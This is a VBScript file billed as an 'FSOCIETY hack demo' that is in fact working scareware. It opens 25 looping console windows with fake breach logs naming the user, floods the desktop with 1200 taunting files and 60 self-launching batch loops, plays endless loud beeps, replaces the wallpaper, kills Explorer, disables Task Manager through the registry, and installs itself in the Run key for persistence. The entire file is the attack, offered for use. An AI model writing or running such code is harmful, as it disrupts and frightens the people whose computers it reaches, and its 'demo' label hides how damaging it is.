'=== FSOCIETY ULTIMATE HACK DEMO v5.0 ===
' LIVE CMD HACK + GROWING MOUSE + MAX TERROR
' Double-click = SEE REAL-TIME HACKING + MOUSE MUTATION!

On Error Resume Next

Dim objShell, fso
Set objShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

'=== ULTRA-REALISTIC LIVE HACK CMD (BIGGER + SCARIER) ===
Sub LiveHackDemoUltra()
    Dim hackScript, tempHack
    tempHack = objShell.ExpandEnvironmentStrings("%TEMP%\fsociety_ultrahack.bat")
    
    hackScript = "@echo off" & vbCrLf & _
                 "color 0C" & vbCrLf & _
                 "title [FSOCIETY] CRITICAL BREACH DETECTED - FBI ACTIVE" & vbCrLf & _
                 "mode con: cols=140 lines=60" & vbCrLf & _
                 ":loop" & vbCrLf & _
                 "cls" & vbCrLf & _
                 "echo." & vbCrLf & _
                 "echo  ^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<" & vbCrLf & _
                 "echo  ^|^|  FSOCIETY ADVANCED PERSISTENT THREAT (APT)  ^|^|" & vbCrLf & _
                 "echo  ^|^|  TARGET: " & objShell.ExpandEnvironmentStrings("%COMPUTERNAME%") & "\" & objShell.ExpandEnvironmentStrings("%USERNAME%") & "  ^|^|" & vbCrLf & _
                 "echo  ^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<^<" & vbCrLf & _
                 "echo." & vbCrLf & _
                 "echo  [2026-04-05 13:37:01] Initial foothold established via EternalBlue CVE-2017-0144" & vbCrLf & _
                 "echo  [2026-04-05 13:37:02] Privilege escalation: SYSTEM token stolen" & vbCrLf & _
                 "echo  [2026-04-05 13:37:03] LSASS process dumped - NTLM hashes extracted:" & vbCrLf & _
                 "echo      Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0" & vbCrLf & _
                 "echo      " & objShell.ExpandEnvironmentStrings("%USERNAME%") & ":1001:...[CRACKED: password123]" & vbCrLf & _
                 "echo  [2026-04-05 13:37:04] RDP enabled - backdoor installed port 1337" & vbCrLf & _
                 "echo  [2026-04-05 13:37:05] Microphone activated - audio streaming to C2" & vbCrLf & _
                 "echo  [2026-04-05 13:37:06] Webcam stream established - 1080p active" & vbCrLf & _
                 "echo  [2026-04-05 13:37:07] Browser history extracted - 2473 sites visited" & vbCrLf & _
                 "echo  [2026-04-05 13:37:08] Bitcoin wallet found: bc1qfsociety1337..." & vbCrLf & _
                 "echo  [2026-04-05 13:37:09] All documents encrypted - AES-256" & vbCrLf & _
                 "echo  [2026-04-05 13:37:10] Persistence: 7 methods deployed" & vbCrLf & _
                 "echo." & vbCrLf & _
                 "echo  ^> C2 BEACON STATUS: ONLINE ^<  Server: fsociety-c2.darkweb.onion:443" & vbCrLf & _
                 "echo." & vbCrLf & _
                 "echo  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^" & vbCrLf & _
                 "echo  ^|^| LAW ENFORCEMENT DETECTED ^|^| FBI ^|^| Interpol ^|^| NSA ^|^|" & vbCrLf & _
                 "echo  ^> YOUR IP: 98.158.142." & Int(Rnd*255) & " traced" & vbCrLf & _
                 "echo  ^> LOCATION: " & objShell.ExpandEnvironmentStrings("%USERDOMAIN%") & vbCrLf & _
                 "echo  ^> STATUS: ARREST WARRANT ISSUED" & vbCrLf & _
                 "echo  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^" & vbCrLf & _
                 "echo." & vbCrLf & _
                 "timeout /t 4 /nobreak >nul" & vbCrLf & _
                 "goto loop"
    
    Set file = fso.CreateTextFile(tempHack, True)
    file.Write hackScript
    file.Close
    
    ' 25x ULTRA LARGE CMD WINDOWS
    Dim i
    For i = 1 To 25
        objShell.Run "start /MAX " & tempHack, 1, False
        WScript.Sleep 250
    Next
End Sub

'=== GROWING MOUSE CURSOR HELL ===
Sub GrowingMouseHell()
    objShell.Run "powershell -WindowStyle Hidden -Command ""Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; $size=32; while($true){$cursor = New-Object System.Drawing.Bitmap($size,$size); $g=[System.Drawing.Graphics]::FromImage($cursor); $g.FillEllipse([System.Drawing.Brushes]::Red,0,0,$size,$size); $g.DrawString('FS',(New-Object System.Drawing.Font('Arial',16,[System.Drawing.FontStyle]::Bold)),[System.Drawing.Brushes]::White,5,5); [System.Windows.Forms.Cursor]::Hide(); [System.Windows.Forms.Cursor]::Show(); $cursor.Dispose(); $size+=2; if($size -gt 200){$size=32}; Start-Sleep .1}""", 0, False
End Sub

'=== TOTAL PC RUIN PHASE ===
Sub TotalRuin()
    WScript.Sleep 8000  ' Let hack show run
    
    Dim desktop, i, file
    desktop = objShell.ExpandEnvironmentStrings("%USERPROFILE%\Desktop")
    
    ' 1200 SCARY FILES
    For i = 1 To 1200
        Set file = fso.CreateTextFile(desktop & "\FSOCIETY_OWNED_" & i & ".txt", True)
        file.WriteLine "💀💀💀 FSOCIETY HAS YOUR SOUL 💀💀💀"
        file.WriteLine "YOUR PC IS DEAD - GO CRY BABY 😂"
        file.WriteLine "FBI HAS YOUR ADDRESS"
        file.WriteLine "ALL DATA STOLEN FOREVER"
        file.Close
    Next
    
    ' RED BAT LOOPS
    For i = 1 To 60
        Set file = fso.CreateTextFile(desktop & "\HELL_" & i & ".bat", True)
        file.WriteLine "@color 4C"
        file.WriteLine "@title PC RUINED"
        file.WriteLine "@echo FSOCIETY WINS"
        file.WriteLine "@echo CRY BABY"
        file.WriteLine "@timeout 2 >nul & goto :a"
        file.Close
        objShell.Run desktop & "\HELL_" & i & ".bat", 7, False
    Next
End Sub

'=== MAXIMUM TROLL EFFECTS ===
Sub MaxTroll()
    ' BLOOD RED WALLPAPER
    objShell.Run "powershell -WindowStyle Hidden -Command ""$img=New-Object System.Drawing.Bitmap(1920,1080);$g=[System.Drawing.Graphics]::FromImage($img);$g.FillRectangle([System.Drawing.Brushes]::DarkRed,0,0,1920,1080);$f=New-Object System.Drawing.Font('Courier New',80);$g.DrawString('FSOCIETY PC DEAD', $f, [System.Drawing.Brushes]::Red, 100,400);$img.Save('%TEMP%\deadpc.jpg');Set-ItemProperty -Path 'HKCU:Control Panel\Desktop' -Name Wallpaper -Value '%TEMP%\deadpc.jpg';rundll32.exe user32.dll,UpdatePerUserSystemParameters""", 0, True
    
    ' MAX VOLUME + INSANE BEEPS
    objShell.Run "powershell -Command ""Add-Type -AssemblyName System.Runtime.WindowsRuntime; [Windows.Media.AudioEndpointVolume,Windows.Base,ContentType=WindowsRuntime]::GetSharedInstance().MasterVolumeLevelScalar = 1""", 0, True
    objShell.Run "powershell -WindowStyle Hidden -Command ""while($true){[console]::beep(40,3000);[console]::beep(1200,1500);sleep .6}""", 0, False
    
    ' DESKTOP KILL/RESTART PANIC
    objShell.Run "taskkill /f /im explorer.exe", 0, True
    WScript.Sleep 3000
    objShell.Run "explorer.exe", 0, True
    
    ' DISABLE TASKMANAGER
    objShell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr", 1, "REG_DWORD"
End Sub

'=== EXECUTION SEQUENCE ===
Sub Main()
    ' 1. LIVE ULTRA HACK SHOW (HUGE VISIBLE CMDS)
    LiveHackDemoUltra()
    
    ' 2. GROWING RED MOUSE
    GrowingMouseHell()
    
    ' 3. TOTAL FILE RUIN
    TotalRuin()
    
    ' 4. MAX TROLL EFFECTS
    MaxTroll()
    
    ' 5. PERSISTENCE
    fso.CopyFile WScript.ScriptFullName, objShell.ExpandEnvironmentStrings("%APPDATA%\fsystem.vbs")
    objShell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\FSystem", "%APPDATA%\fsystem.vbs"
    
    Do
        WScript.Sleep 60000
    Loop
End Sub

Main